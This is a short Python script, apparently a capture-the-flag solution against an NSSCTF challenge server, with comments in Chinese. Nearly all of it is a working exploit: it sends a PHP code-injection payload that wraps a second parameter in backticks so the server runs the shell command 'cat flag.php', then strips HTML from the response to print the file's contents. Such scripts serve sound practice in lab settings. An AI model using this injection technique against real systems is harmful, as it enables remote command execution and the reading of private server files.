import requests
import html

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"
r = requests.get(url, params={
    'get': '`$_GET[1]`;',
    '1': 'cat flag.php'
})

# 获取 </code> 后的内容
if '</code>' in r.text:
    raw = r.text.split('</code>', 1)[1]
    # HTML 解码
    decoded = html.unescape(raw)
    # 移除 HTML 标签
    import re
    clean = re.sub(r'<[^>]+>', '', decoded)
    print(clean)